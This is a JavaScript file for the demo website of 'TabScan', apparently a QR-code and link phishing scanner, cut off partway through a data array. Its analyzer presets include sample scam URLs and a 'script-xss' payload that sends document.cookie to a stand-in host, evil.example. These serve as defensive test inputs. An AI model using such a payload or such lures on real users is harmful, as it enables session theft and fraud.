(function () {
  "use strict";

  const Engine = globalThis.TabScanEngine || null;
  const QrLibs = globalThis.TabScanQrLibs || null;

  const LINKED_NVIDIA_MODELS = [
    { id: "nvidia/nemotron-3.5-lightning-30b-a3b", label: "NVIDIA Nemotron 3.5 Lightning (Fast)" },
    { id: "nvidia/nemotron-3-nano-omni-30b-a3b-reasoning", label: "NVIDIA Nemotron 3 Nano 30B" },
    { id: "qwen/qwen4-35b-a3b", label: "Qwen 4 35B" },
  ];

  const STORAGE_KEY = "tabscan_web_demo_v2";
  const REDUCED_MOTION = window.matchMedia("(prefers-reduced-motion: reduce)").matches;

  const PRESETS = {
    "chatgpt-qr": {
      mode: "qr",
      payload: "https://devansh1723.github.io/my-phishing-site/",
      anchor: "",
    },
    "paypal-spoof": {
      mode: "link",
      payload: "https://paypa1-account-verify.top/login?session=expire",
      anchor: "PayPal Billing Security",
    },
    "upi-scam": {
      mode: "qr",
      payload: "upi://pay?pa=refund-support@ybl&pn=Instant%20Cashback&am=4999&cu=INR&tn=Claim%20Prize",
      anchor: "",
    },
    "wifi-open": {
      mode: "qr",
      payload: "WIFI:T:nopass;S:Airport_Free_WiFi;;",
      anchor: "",
    },
    shortener: {
      mode: "link",
      payload: "https://bit.ly/3xVerifyAccountNow",
      anchor: "Urgent Account Verification",
    },
    "script-xss": {
      mode: "qr",
      payload: "javascript:fetch('https://evil.example/steal?c='+document.cookie)",
      anchor: "",
    },
    "safe-google": {
      mode: "link",
      payload: "https://www.google.com/",
      anchor: "Google Search",
    },
  };

  const state = {
    onlineModel: Engine ? Engine.createEmptyOnlineModel() : { totalObserved: 0, feedbackUpdates: 0 },
    patterns: [],
    allowlistDomains: [],
    history: [],
    sandboxMode: "qr",
    currentAnalysis: null,
    activeFeatureIdx: 0,
    activeTechIdx: 0,
    vaultFilter: "all",
    vaultSourceFilter: "all",
    vaultSearch: "",
    camStream: null,
    camTimer: null,
    camDetector: null,
    camLastRaw: "",
    camLastScanAt: 0,
    camRecent: [],
    currentCamAnalysis: null,
  };

  function $(id) {
    return document.getElementById(id);
  }

  function escapeHtml(value) {
    return String(value ?? "")
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;")
      .replace(/'/g, "&#39;");
  }

  function verdictLabel(verdict) {
    if (verdict === "dangerous") return "UNSAFE";
    if (verdict === "caution") return "SUSPICIOUS";
    return "SAFE";
  }

  function isHttpOpenable(url) {
    if (!url) return false;
    try {
      const parsed = new URL(url);
      return parsed.protocol === "http:" || parsed.protocol === "https:";
    } catch {
      return false;
    }
  }

  function getOpenableTarget(analysis) {
    if (!analysis) return "";
    const candidate = analysis.resolvedUrl || analysis.payload?.url || analysis.displayTarget || analysis.rawContent;
    return isHttpOpenable(candidate) ? candidate : "";
  }

  function openTargetSafely(analysis) {
    const target = getOpenableTarget(analysis);
    if (!target) return;
    if (
      analysis.verdict === "dangerous" &&
      !window.confirm(`TabScan flagged this target as UNSAFE (${analysis.score}/100):\n\n${target}\n\nOpen in a new tab anyway?`)
    ) {
      return;
    }
    window.open(target, "_blank", "noopener,noreferrer");
  }

  function downloadBlob(blob, filename) {
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    a.remove();
    window.setTimeout(() => URL.revokeObjectURL(url), 1000);
  }

  /* ==========================================================================
     1. GLOBAL SCROLL PROGRESS, STICKY NAV, MOBILE DRAWER & MOTION EFFECTS
     ========================================================================== */
  function initGlobalChrome() {
    const progressEl = $("scroll-progress");
    const stickyNav = $("sticky-nav");
    const navDepthPill = $("nav-depth-pill");
    const cloudParallaxEls = Array.from(document.querySelectorAll("[data-parallax-y]"));
    const pxEls = Array.from(document.querySelectorAll("[data-px-y], [data-px-scale], [data-px-rot], [data-px-tilt]"));
    const tickerViewport = document.querySelector(".ticker-viewport");

    const cpOrb1 = $("cp-orb-1");
    const cpOrb2 = $("cp-orb-2");
    const cpOrb3 = $("cp-orb-3");
    const cpOrb4 = $("cp-orb-4");
    const cpRing1 = $("cp-ring-1");
    const cpRing2 = $("cp-ring-2");

    const sections = [
      { id: "top", label: "Home" },
      { id: "overview", label: "Why TabScan" },
      { id: "capabilities", label: "What It Does" },
      { id: "features", label: "Features" },
      { id: "tech-stack", label: "Tech Stack" },
      { id: "testbench", label: "Try It" },
      { id: "downloads-preview", label: "Downloads" },
    ]
      .map((item) => ({ ...item, el: $(item.id) }))
      .filter((item) => item.el);

    let targetScrollY = window.scrollY || window.pageYOffset || 0;
    let smoothScrollY = targetScrollY;
    let prevSmoothY = targetScrollY;
    let rafId = 0;

    const renderScrollFrame = () => {
      rafId = 0;
      const vh = Math.max(1, window.innerHeight || 800);
      const maxScroll = Math.max(1, document.documentElement.scrollHeight - vh);

      if (REDUCED_MOTION) {
        smoothScrollY = targetScrollY;
      } else {
        smoothScrollY += (targetScrollY - smoothScrollY) * 0.14;
        if (Math.abs(targetScrollY - smoothScrollY) < 0.18) {
          smoothScrollY = targetScrollY;
        }
      }

      const scrollVel = smoothScrollY - prevSmoothY;
      prevSmoothY = smoothScrollY;
      const globalProgress = Math.min(1, Math.max(0, smoothScrollY / maxScroll));
      const pct = globalProgress * 100;

      if (progressEl) {
        progressEl.style.width = `${pct.toFixed(1)}%`;
      }
      if (stickyNav) {
        stickyNav.classList.toggle("is-visible", targetScrollY > 260);
      }
      if (navDepthPill && sections.length > 0) {
        let label = sections[0].label;
        for (const s of sections) {
          if (s.el.getBoundingClientRect().top <= vh * 0.38) {
            label = s.label;
          }
        }
        navDepthPill.textContent = `${Math.round(pct)}% \u2022 ${label}`;
      }

      if (!REDUCED_MOTION) {
        // 1. Continuous top-to-bottom sky & lime atmospheric backdrop (0.0 -> 1.0)
        if (cpOrb1) {
          cpOrb1.style.translate = `${(Math.sin(globalProgress * Math.PI * 2) * 84).toFixed(1)}px ${(globalProgress * -vh * 0.42).toFixed(1)}px`;
          cpOrb1.style.scale = (1 + Math.sin(globalProgress * Math.PI) * 0.16).toFixed(3);
        }
        if (cpOrb2) {
          cpOrb2.style.translate = `${(-Math.cos(globalProgress * Math.PI * 1.5) * 76).toFixed(1)}px ${(globalProgress * -vh * 0.56).toFixed(1)}px`;
        }
        if (cpOrb3) {
          cpOrb3.style.translate = `${(globalProgress * 115).toFixed(1)}px ${((1 - globalProgress) * 90 - 45).toFixed(1)}px`;
        }
        if (cpOrb4) {
          cpOrb4.style.translate = `${(-globalProgress * 100).toFixed(1)}px ${(Math.sin(globalProgress * Math.PI * 3) * 52).toFixed(1)}px`;
        }
        if (cpRing1) {
          cpRing1.style.translate = `${(Math.sin(globalProgress * Math.PI * 2) * 34).toFixed(1)}px ${(globalProgress * -vh * 0.24).toFixed(1)}px`;
          cpRing1.style.rotate = `${(globalProgress * 220).toFixed(1)}deg`;
        }
        if (cpRing2) {
          cpRing2.style.translate = `${(-Math.sin(globalProgress * Math.PI * 2) * 30).toFixed(1)}px ${(globalProgress * -vh * 0.18).toFixed(1)}px`;
          cpRing2.style.rotate = `${(-globalProgress * 180).toFixed(1)}deg`;
        }

        // 2. Hero clouds
        for (const el of cloudParallaxEls) {
          const factor = Number.parseFloat(el.dataset.parallaxY || "0");
          const offset = Math.min(vh, smoothScrollY) * factor * -0.4;
          el.style.translate = `0px ${offset.toFixed(1)}px`;
        }

        // 3. Velocity-reactive ticker tilt
        if (tickerViewport) {
          const skew = Math.max(-2.6, Math.min(2.6, scrollVel * -0.07));
          tickerViewport.style.transform = `skewX(${skew.toFixed(2)}deg)`;
        }

        // 4. Continuous viewport-normalized parallax on existing website elements (top -> bottom)
        const narrowScreen = window.innerWidth <= 900;
        for (const el of pxEls) {
          if (el.classList.contains("reveal") && !el.classList.contains("is-in")) continue;
          const py = Number.parseFloat(el.dataset.pxY || "0");
          const ps = Number.parseFloat(el.dataset.pxScale || "0");
          const pr = Number.parseFloat(el.dataset.pxRot || "0");
          const pt = Number.parseFloat(el.dataset.pxTilt || "0");

          const rect = el.getBoundingClientRect();
          const centerDist = rect.top + rect.height * 0.5 - vh * 0.5;
          const clamped = Math.max(-vh * 1.15, Math.min(vh * 1.15, centerDist));
          const norm = clamped / vh;

          if (py !== 0 && !narrowScreen) {
            const ty = clamped * py * -0.26;
            el.style.translate = `0px ${ty.toFixed(1)}px`;
          } else if (narrowScreen && py !== 0) {
            el.style.translate = "";
          }

          if (ps !== 0) {
            const sc = Math.max(0.92, Math.min(1.06, 1 - Math.abs(norm) * ps * 1.25));
            el.style.scale = sc.toFixed(3);
          }

          if (pr !== 0) {
            const deg = (norm * pr * 160 + globalProgress * pr * 280).toFixed(1);
            el.style.rotate = `${deg}deg`;
          }

          if (pt !== 0 && !narrowScreen) {
            const rx = (-norm * pt).toFixed(2);
            el.style.transform = `perspective(1200px) rotateX(${rx}deg)`;
          } else if (pt !== 0) {
            el.style.transform = "";
          }
        }
      }

      if (!REDUCED_MOTION && (Math.abs(targetScrollY - smoothScrollY) >= 0.18 || Math.abs(scrollVel) > 0.12)) {
        rafId = window.requestAnimationFrame(renderScrollFrame);
      }
    };

    const scheduleScrollFrame = () => {
      targetScrollY = window.scrollY || window.pageYOffset || 0;
      if (!rafId) {
        rafId = window.requestAnimationFrame(renderScrollFrame);
      }
    };

    window.addEventListener("scroll", scheduleScrollFrame, { passive: true });
    window.addEventListener("resize", scheduleScrollFrame, { passive: true });
    renderScrollFrame();

    // Reveal observer + animated counters
    const revealEls = Array.from(document.querySelectorAll(".reveal"));
    if ("IntersectionObserver" in window) {
      const revObs = new IntersectionObserver(
        (entries) => {
          for (const entry of entries) {
            if (entry.isIntersecting) {
              entry.target.classList.add("is-in");
              revObs.unobserve(entry.target);
            }
          }
        },
        { threshold: 0.12 },
      );
      revealEls.forEach((el) => revObs.observe(el));
    } else {
      revealEls.forEach((el) => el.classList.add("is-in"));
    }

    const countEls = Array.from(document.querySelectorAll("[data-count-to]"));
    const animateCount = (el) => {
      if (el.dataset.counted === "1") return;
      el.dataset.counted = "1";
      const target = Number.parseFloat(el.dataset.countTo || "0");
      const suffix = el.dataset.countSuffix || "";
      if (REDUCED_MOTION || !Number.isFinite(target)) {
        el.textContent = `${target}${suffix}`;
        return;
      }
      const start = performance.now();
      const duration = 900;
      const tick = (now) => {
        const t = Math.min(1, (now - start) / duration);
        const eased = 1 - Math.pow(1 - t, 3);
        el.textContent = `${Math.round(target * eased)}${suffix}`;
        if (t < 1) {
          window.requestAnimationFrame(tick);
        } else {
          el.textContent = `${target}${suffix}`;
        }
      };
      window.requestAnimationFrame(tick);
    };

    if ("IntersectionObserver" in window && countEls.length > 0) {
      const cntObs = new IntersectionObserver(
        (entries) => {
          for (const entry of entries) {
            if (entry.isIntersecting) {
              animateCount(entry.target);
              cntObs.unobserve(entry.target);
            }
          }
        },
        { threshold: 0.3 },
      );
      countEls.forEach((el) => cntObs.observe(el));
    }

    // Mobile drawer
    const drawer = $("mobile-drawer");
    $("mobile-menu-open")?.addEventListener("click", () => {
      if (drawer) drawer.hidden = false;
    });
    $("mobile-menu-close")?.addEventListener("click", () => {
      if (drawer) drawer.hidden = true;
    });
    drawer?.addEventListener("click", (e) => {
      if (e.target === drawer) drawer.hidden = true;
    });
    drawer?.querySelectorAll("a").forEach((link) => {
      link.addEventListener("click", () => {
        drawer.hidden = true;
      });
    });

    // Cursor spotlight + magnetic buttons
    if (!REDUCED_MOTION) {
      document.querySelectorAll(".bento-card, .wheel-card").forEach((card) => {
        card.addEventListener("pointermove", (e) => {
          const rect = card.getBoundingClientRect();
          card.style.setProperty("--mx", `${(e.clientX - rect.left).toFixed(1)}px`);
          card.style.setProperty("--my", `${(e.clientY - rect.top).toFixed(1)}px`);
        });
      });

      document.querySelectorAll("[data-magnetic]").forEach((btn) => {
        btn.addEventListener("pointermove", (e) => {
          const rect = btn.getBoundingClientRect();
          const dx = (e.clientX - (rect.left + rect.width * 0.5)) * 0.2;
          const dy = (e.clientY - (rect.top + rect.height * 0.5)) * 0.24;
          btn.style.transform = `translate3d(${dx.toFixed(1)}px, ${dy.toFixed(1)}px, 0)`;
        });
        btn.addEventListener("pointerleave", () => {
          btn.style.transform = "";
        });
      });
    }
  }

  /* ==========================================================================
     2. HERO 3D DYNAMIC & INTERACTIVE AUTO-SCROLLING CIRCULAR WHEEL
     ========================================================================== */
  function initHeroCircularWheel() {
    const stage = $("hero-wheel-stage");
    const ring = $("hero-wheel-ring");
    if (!stage || !ring) return;

    const cards = Array.from(ring.querySelectorAll(".wheel-card"));
    const count = cards.length;
    if (count === 0) return;

    const indexPill = $("wheel-index-pill");
    const activeLabelEl = $("wheel-active-label");
    const dotsWrap = $("wheel-dots");
    const pauseBtn = $("wheel-pause-btn");
    const prevBtn = $("wheel-prev-btn");
    const nextBtn = $("wheel-next-btn");

    // Draw real QR inside the camera card
    const wheelQr = $("wheel-qr-sample");
    if (wheelQr && QrLibs?.qrToCanvas) {
      QrLibs.qrToCanvas(wheelQr, "https://devansh1723.github.io/my-phishing-site/", 46);
    }

    const stepRad = (Math.PI * 2) / count;
    let angle = 0;
    let targetAngle = 0;
    let velocity = 0;
    let autoSpin = !REDUCED_MOTION;
    let isHovered = false;
    let isDragging = false;
    let dragStartX = 0;
    let dragStartAngle = 0;
    let dragMoved = 0;
    let lastDragX = 0;
    let lastDragTime = 0;
    let frontIndex = 0;

    // Build pagination dots
    const dots = [];
    if (dotsWrap) {
      dotsWrap.innerHTML = "";
      cards.forEach((_, idx) => {
        const dot = document.createElement("button");
        dot.type = "button";
        dot.className = "wheel-dot";
        dot.setAttribute("aria-label", `Focus wheel card ${idx + 1}`);
        dot.addEventListener("click", () => focusCard(idx));
        dotsWrap.appendChild(dot);
        dots.push(dot);
      });
    }

    function normalizeAngle(rad) {
      let a = rad % (Math.PI * 2);
      if (a > Math.PI) a -= Math.PI * 2;
      if (a < -Math.PI) a += Math.PI * 2;
      return a;
    }

    function focusCard(idx) {
      const desiredMod = -idx * stepRad;
      const diff = normalizeAngle(desiredMod - targetAngle);
      targetAngle += diff;
      velocity = 0;
    }

    function updateDock(idx) {
      if (indexPill) indexPill.textContent = `${idx + 1} / ${count}`;
      if (activeLabelEl) activeLabelEl.textContent = cards[idx]?.dataset.label || "";
      dots.forEach((dot, i) => dot.classList.toggle("is-active", i === idx));
      cards.forEach((card, i) => card.classList.toggle("is-front", i === idx));
    }

    function activateCardAction(card) {
      const presetKey = card.dataset.preset;
      const targetSel = card.dataset.target;
      const tabKey = card.dataset.tab;
      const href = card.dataset.href;

      if (href) {
        window.location.href = href;
        return;
      }

      if (presetKey && PRESETS[presetKey]) {
        const preset = PRESETS[presetKey];
        const payloadInput = $("tb-payload-input");
        const anchorInput = $("tb-anchor-input");
        if (payloadInput && anchorInput) {
          switchTestbenchTab("analyzer");
          setSandboxMode(preset.mode);
          payloadInput.value = preset.payload;
          anchorInput.value = preset.anchor || "";
          runTestbenchAnalysis();
        }
        $("testbench")?.scrollIntoView({ behavior: "smooth" });
        return;
      }

      if (tabKey) {
        switchTestbenchTab(tabKey);
      }
      if (targetSel) {
        document.querySelector(targetSel)?.scrollIntoView({ behavior: "smooth" });
      }
    }

    // Drag & Throw Momentum
    stage.addEventListener("pointerdown", (e) => {
      if (e.button !== 0) return;
      isDragging = true;
      dragMoved = 0;
      dragStartX = e.clientX;
      lastDragX = e.clientX;
      lastDragTime = performance.now();
      dragStartAngle = targetAngle;
      velocity = 0;
      stage.classList.add("is-dragging");
      stage.setPointerCapture?.(e.pointerId);
    });

    stage.addEventListener("pointermove", (e) => {
      if (!isDragging) return;
      const dx = e.clientX - dragStartX;
      dragMoved = Math.max(dragMoved, Math.abs(dx));
      const now = performance.now();
      const dt = Math.max(8, now - lastDragTime);
      const instDx = e.clientX - lastDragX;
      velocity = (instDx / dt) * 0.045;
      lastDragX = e.clientX;
      lastDragTime = now;

      targetAngle = dragStartAngle + dx * 0.0046;
      angle = targetAngle;
    });

    const endDrag = (e) => {
      if (!isDragging) return;
      isDragging = false;
      stage.classList.remove("is-dragging");
      try {
        stage.releasePointerCapture?.(e.pointerId);
      } catch {
        // Ignore if pointer was not captured.
      }
    };

    stage.addEventListener("pointerup", endDrag);
    stage.addEventListener("pointercancel", endDrag);

    stage.addEventListener("mouseenter", () => {
      isHovered = true;
    });
    stage.addEventListener("mouseleave", () => {
      isHovered = false;
    });

    // Horizontal trackpad / shift-wheel scrub on stage
    stage.addEventListener(
      "wheel",
      (e) => {
        const delta = Math.abs(e.deltaX) > Math.abs(e.deltaY) ? e.deltaX : e.shiftKey ? e.deltaY : 0;
        if (Math.abs(delta) > 1) {
          e.preventDefault();
          targetAngle -= delta * 0.0022;
        }
      },
      { passive: false },
    );

    // Keyboard navigation
    stage.addEventListener("keydown", (e) => {
      if (e.key === "ArrowLeft") {
        e.preventDefault();
        focusCard((frontIndex - 1 + count) % count);
      } else if (e.key === "ArrowRight") {
        e.preventDefault();
        focusCard((frontIndex + 1) % count);
      }
    });

    cards.forEach((card, idx) => {
      card.addEventListener("click", () => {
        if (dragMoved > 8) return;
        if (idx === frontIndex) {
          activateCardAction(card);
        } else {
          focusCard(idx);
        }
      });
    });

    prevBtn?.addEventListener("click", () => {
      focusCard((frontIndex - 1 + count) % count);
    });

    nextBtn?.addEventListener("click", () => {
      focusCard((frontIndex + 1) % count);
    });

    const syncPauseLabel = () => {
      if (pauseBtn) {
        pauseBtn.textContent = autoSpin ? "Auto-Spin: ON" : "Auto-Spin: OFF";
      }
    };
    syncPauseLabel();

    pauseBtn?.addEventListener("click", () => {
      autoSpin = !autoSpin;
      syncPauseLabel();
    });

    // Continuous Animation Loop (3D Circular Orbit)
    let lastTime = performance.now();
    function tick(now) {
      const dt = Math.min(0.05, (now - lastTime) / 1000);
      lastTime = now;

      if (!isDragging) {
        if (Math.abs(velocity) > 0.0004) {
          targetAngle += velocity;
          velocity *= 0.92;
        } else if (autoSpin && !isHovered) {
          targetAngle -= dt * 0.24;
        }
        angle += (targetAngle - angle) * 0.14;
      }

      const stageWidth = stage.clientWidth || 1000;
      const scrollSpread = Math.min(1.1, (window.scrollY || 0) / 700);
      const radiusX = Math.min(485, Math.max(255, stageWidth * (0.39 + scrollSpread * 0.025)));
      const radiusZ = Math.min(250, Math.max(145, stageWidth * 0.2));
      const arcDip = stageWidth < 680 ? 18 : 28;

      let bestIdx = 0;
      let bestCos = -2;

      for (let i = 0; i < count; i++) {
        const theta = normalizeAngle(angle + i * stepRad);
        const sinA = Math.sin(theta);
        const cosA = Math.cos(theta);

        if (cosA > bestCos) {
          bestCos = cosA;
          bestIdx = i;
        }

        const x = sinA * radiusX;
        const z = (cosA - 1) * radiusZ;
        const y = (1 - cosA) * arcDip;
        const rotY = (-theta * 180) / Math.PI * 0.56;
        const rotZ = sinA * -3.5;
        const scale = 0.64 + 0.40 * ((cosA + 1) * 0.5);
        const opacity = cosA > -0.05 ? Math.min(1, Math.max(0, (cosA + 0.05) * 1.48)) : 0;
        const zIndex = Math.round((cosA + 1) * 100);

        const card = cards[i];
        card.style.transform = `translate3d(${x.toFixed(1)}px, ${y.toFixed(1)}px, ${z.toFixed(1)}px) rotateY(${rotY.toFixed(2)}deg) rotateZ(${rotZ.toFixed(2)}deg) scale(${scale.toFixed(3)})`;
        card.style.opacity = opacity.toFixed(3);
        card.style.zIndex = String(zIndex);
        card.style.pointerEvents = opacity > 0.28 ? "auto" : "none";
      }

      if (bestIdx !== frontIndex) {
        frontIndex = bestIdx;
        updateDock(frontIndex);
      }

      window.requestAnimationFrame(tick);
    }

    updateDock(0);
    window.requestAnimationFrame(tick);
  }

  /* ==========================================================================
     3. TINYPOD-STYLE STICKY SCROLL-DRIVEN FEATURES SHOWCASE
     ========================================================================== */
  const FEATURE_SCENES = [
    {
      url: "https://event-poster.example/checkin",
      tag: "01 \u2022 AUTO SCAN",
      verdictClass: "caution",
      verdictText: "CHECKING PAGE",
      footer: "1 / 5 \u2022 Reads QRs & Links Automatically",
      progress: "20%",
      html: `
        <div style="display:flex;align-items:center;gap:14px;padding:14px;border-radius:16px;background:rgba(255,255,255,0.06);border:1px solid rgba(255,255,255,0.1);">
          <div style="width:58px;height:58px;border-radius:12px;background:#fff;padding:6px;display:grid;place-items:center;flex-shrink:0;">
            <div style="width:100%;height:100%;border:3px solid #0b1117;border-radius:4px;position:relative;">
              <span style="position:absolute;inset:8px;background:#0b1117;"></span>
            </div>
          </div>
          <div>
            <div style="font-weight:700;font-size:0.98rem;">3 QR Codes Found on Page</div>
            <div style="font-size:0.8rem;color:#94a3b8;margin-top:4px;">TabScan reads QR images and links in the background while you browse.</div>
          </div>
        </div>
        <div style="margin-top:14px;display:grid;grid-template-columns:1fr 1fr;gap:10px;font-family:var(--font-mono);font-size:0.74rem;">
          <div style="padding:10px;border-radius:12px;background:rgba(16,185,129,0.12);color:#6ee7b7;">Page Images &rarr; Checked</div>
          <div style="padding:10px;border-radius:12px;background:rgba(12,136,240,0.18);color:#7dd3fc;">Page Links &rarr; Checked</div>
        </div>
      `,
    },
    {
      url: "https://bit.ly/3xVerifyAccountNow \u2192 paypa1-verify.top",
      tag: "02 \u2022 CHECKS DESTINATION",
      verdictClass: "dangerous",
      verdictText: "SCORE 11 / 100",
      footer: "2 / 5 \u2022 Expands Short Links & Spots Fakes",
      progress: "40%",
      html: `
        <div style="padding:14px;border-radius:16px;background:rgba(225,29,72,0.14);border:1px solid rgba(244,63,94,0.34);">
          <div style="display:flex;justify-content:space-between;font-family:var(--font-mono);font-size:0.74rem;color:#fda4af;">
            <span>HIDDEN LINK UNCOVERED</span>
            <span>94% RISK</span>
          </div>
          <div style="margin-top:8px;font-weight:700;font-size:1rem;">Fake Brand Spelling Detected</div>
          <ul style="margin:10px 0 0 18px;font-size:0.8rem;color:#fecdd3;display:grid;gap:4px;">
            <li>Spelled <code>paypa1</code> instead of <code>paypal.com</code></li>
            <li>Shortened link hid the real destination</li>
            <li>Matches common login scam wording</li>
          </ul>
        </div>
      `,
    },
    {
      url: "https://devansh1723.github.io/my-phishing-site/",
      tag: "03 \u2022 CLEAR ALERT",
      verdictClass: "dangerous",
      verdictText: "UNSAFE",
      footer: "3 / 5 \u2022 Silent When Safe, Clear on Risk",
      progress: "60%",
      html: `
        <div class="hud-sim-card">
          <div class="hud-sim-head">
            <span class="verdict-pill dangerous">UNSAFE &bull; 14/100</span>
            <button type="button" class="hud-sim-close" title="Close alert" aria-label="Close alert">&times;</button>
          </div>
          <div style="font-weight:700;font-size:0.98rem;margin-top:10px;">This QR looks like a phishing scam</div>
          <div class="mono" style="font-size:0.74rem;color:#be123c;margin-top:4px;">https://devansh1723.github.io/my-phishing-site/</div>
          <p style="font-size:0.8rem;color:#475569;margin-top:8px;">
            Safe links never pop up. Risky ones show a small warning card you can dismiss or review.
          </p>
          <div style="display:flex;gap:8px;margin-top:10px;">
            <span class="tb-btn primary" style="padding:5px 12px;font-size:0.72rem;">Open</span>
            <span class="tb-btn danger" style="padding:5px 12px;font-size:0.72rem;">It's a Scam</span>
          </div>
        </div>
      `,
    },
    {
      url: "https://new-burner-domain-849.github.io/my-phishing-site/",
      tag: "04 \u2022 SMART MEMORY",
      verdictClass: "dangerous",
      verdictText: "REPEAT SCAM",
      footer: "4 / 5 \u2022 Remembers Scams Automatically",
      progress: "80%",
      html: `
        <div style="padding:16px;border-radius:16px;background:rgba(216,255,84,0.1);border:1px solid rgba(216,255,84,0.34);">
          <div class="mono" style="font-size:0.72rem;color:#d8ff54;">SIMILAR TO A PAST SCAM</div>
          <div style="font-weight:700;font-size:1.05rem;margin-top:6px;">Caught even on a brand-new URL</div>
          <p style="font-size:0.82rem;color:#cbd5e1;margin-top:6px;">
            When scammers switch to a new domain, TabScan recognizes the same layout and blocks the trick right away.
          </p>
        </div>
      `,
    },
    {
      url: "Camera QR Scanner & Scan History",
      tag: "05 \u2022 CAMERA & HISTORY",
      verdictClass: "safe",
      verdictText: "SAVED LOCALLY",
      footer: "5 / 5 \u2022 Webcam Scan + Backup",
      progress: "100%",
      html: `
        <div style="display:grid;grid-template-columns:1fr 1fr;gap:12px;">
          <div style="padding:14px;border-radius:14px;background:rgba(255,255,255,0.06);border:1px solid rgba(255,255,255,0.12);">
            <div class="mono" style="font-size:0.7rem;color:#7dd3fc;">CAMERA SCAN</div>
            <div style="font-weight:700;margin-top:6px;">Check Paper QRs</div>
            <div style="font-size:0.78rem;color:#94a3b8;margin-top:4px;">Scan posters or menus with your webcam or a photo.</div>
          </div>
          <div style="padding:14px;border-radius:14px;background:rgba(216,255,84,0.12);border:1px solid rgba(216,255,84,0.32);">
            <div class="mono" style="font-size:0.7rem;color:#d8ff54;">500 MB HISTORY</div>
            <div style="font-weight:700;margin-top:6px;">Download .ZIP</div>
            <div style="font-size:0.78rem;color:#cbd5e1;margin-top:4px;">All history stays on your PC and exports in one click.</div>
          </div>
        </div>
      `,
    },
  ];

  function initStickyFeatures() {
    const chapters = Array.from(document.querySelectorAll(".feature-chapter[data-feature-step]"));
    const stageBody = $("stage-body");
    if (chapters.length === 0 || !stageBody) return;

    stageBody.innerHTML = FEATURE_SCENES.map(
      (scene, i) => `<div class="stage-scene ${i === 0 ? "is-active" : "is-below"}" data-scene-idx="${i}">${scene.html}</div>`,
    ).join("");
    const sceneEls = Array.from(stageBody.querySelectorAll(".stage-scene"));

    function setFeatureScene(idx) {
      const scene = FEATURE_SCENES[idx] || FEATURE_SCENES[0];
      state.activeFeatureIdx = idx;

      chapters.forEach((ch, i) => ch.classList.toggle("is-active", i === idx));
      sceneEls.forEach((el, i) => {
        el.classList.toggle("is-active", i === idx);
        el.classList.toggle("is-above", i < idx);
        el.classList.toggle("is-below", i > idx);
      });

      $("stage-url-bar").textContent = scene.url;
      $("stage-step-tag").textContent = scene.tag;
      const chip = $("stage-verdict-chip");
      chip.className = `verdict-pill ${scene.verdictClass}`;
      chip.textContent = scene.verdictText;
      $("stage-footer-label").textContent = scene.footer;
      $("stage-progress-fill").style.width = scene.progress;
    }

    chapters.forEach((ch, idx) => {
      ch.addEventListener("click", () => setFeatureScene(idx));
    });

    const onScroll = () => {
      const probeY = (window.innerHeight || 800) * 0.44;
      let active = 0;
      chapters.forEach((ch, idx) => {
        if (ch.getBoundingClientRect().top <= probeY) {
          active = idx;
        }
      });
      if (active !== state.activeFeatureIdx) {
        setFeatureScene(active);
      }
    };

    window.addEventListener("scroll", onScroll, { passive: true });
    setFeatureScene(0);
  }

  /* ==========================================================================
     4. TINYPOD-INSPIRED TECH STACK TACTILE WHEEL DIAL
     ========================================================================== */
  const TECH_LAYERS = [
    {
      tag: "Step 01",
      shortTitle: "Browser Extension",
      badge: "PART 01 \u2022 BROWSER ADD-ON",
      file: "Manifest V3",
      title: "Fast & Lightweight Browser Add-On",
      desc: "Built on Chromium's modern Manifest V3 standard so it only runs when inspecting a link or QR code—never slowing down your browser.",
      specs: [
        ["Runs On", "Chrome, Brave, Edge, Arc, Opera, Vivaldi"],
        ["Memory Footprint", "Sleeps when idle"],
        ["Page Alerts", "Compact, X-closable card"],
        ["Setup Time", "Under 30 seconds"],
      ],
    },
    {
      tag: "Step 02",
      shortTitle: "QR Code Reader",
      badge: "PART 02 \u2022 QR DECODER",
      file: "BarcodeDetector + jsQR",
      title: "Reads Any QR On Screen or Camera",
      desc: "Extracts hidden links, Wi-Fi passwords, payment requests, and text from webpage images, webcam streams, or uploaded screenshots.",
      specs: [
        ["Webpage QRs", "Images, Canvases & SVG Icons"],
        ["Physical QRs", "Live Webcam + Image Upload"],
        ["Dark Mode QRs", "Automatic Color Inversion"],
        ["Formats Read", "Links, UPI, Wi-Fi, SMS, Contacts"],
      ],
    },
    {
      tag: "Step 03",
      shortTitle: "Smart Scorer",
      badge: "PART 03 \u2022 TABSCAN ML v3.0",
      file: "25+ Safety Checks",
      title: "On-Device Scam Detector (0 to 100)",
      desc: "Checks 25+ safety clues directly on your computer—spotting fake bank lookalikes, sketchy domains, and deceptive redirect links in milliseconds.",
      specs: [
        ["Safe (76\u2013100)", "Logged quietly, zero popups"],
        ["Suspicious (45\u201375)", "Yellow caution alert"],
        ["Unsafe (0\u201344)", "Red warning before you open"],
        ["Privacy", "Runs 100% locally in browser"],
      ],
    },
    {
      tag: "Step 04",
      shortTitle: "Scam Memory",
      badge: "PART 04 \u2022 FEEDBACK LOOP",
      file: "Remembers 600+ Patterns",
      title: "Gets Smarter From Every Scan",
      desc: "Remembers the shape and wording of scams you mark, so if scammers launch the same trick on a brand-new website, TabScan still catches it.",
      specs: [
        ["Automatic Learning", "Updates safe & risky baselines"],
        ["Your Feedback", "It's a Scam / It's Safe buttons"],
        ["Pattern Memory", "Up to 600 local scam templates"],
        ["Trusted List", "Allowlist your favorite sites"],
      ],
    },
    {
      tag: "Step 05",
      shortTitle: "AI & Live Checks",
      badge: "PART 05 \u2022 OPTIONAL HELPERS",
      file: "URLhaus + NVIDIA AI",
      title: "Link Unshortener & Simple-Words AI",
      desc: "Optionally peeks behind short links (like bit.ly), checks public malware lists, and uses NVIDIA AI (with your key) to explain threats in plain English.",
      specs: [
        ["Short Links", "Follows bit.ly redirects safely"],
        ["Malware Check", "Optional URLhaus lookup"],
        ["AI Summaries", "Optional NVIDIA NIM (BYO Key)"],
        ["Offline Fallback", "Instant plain-English built in"],
      ],
    },
    {
      tag: "Step 06",
      shortTitle: "Local Vault",
      badge: "PART 06 \u2022 YOUR STORAGE",
      file: "500 MB + .ZIP Export",
      title: "Private Scan History on Your PC",
      desc: "Keeps up to 500 MB of your scan history inside your browser and lets you download everything as a neat ZIP or JSON backup anytime.",
      specs: [
        ["Storage Limit", "500 MB local browser vault"],
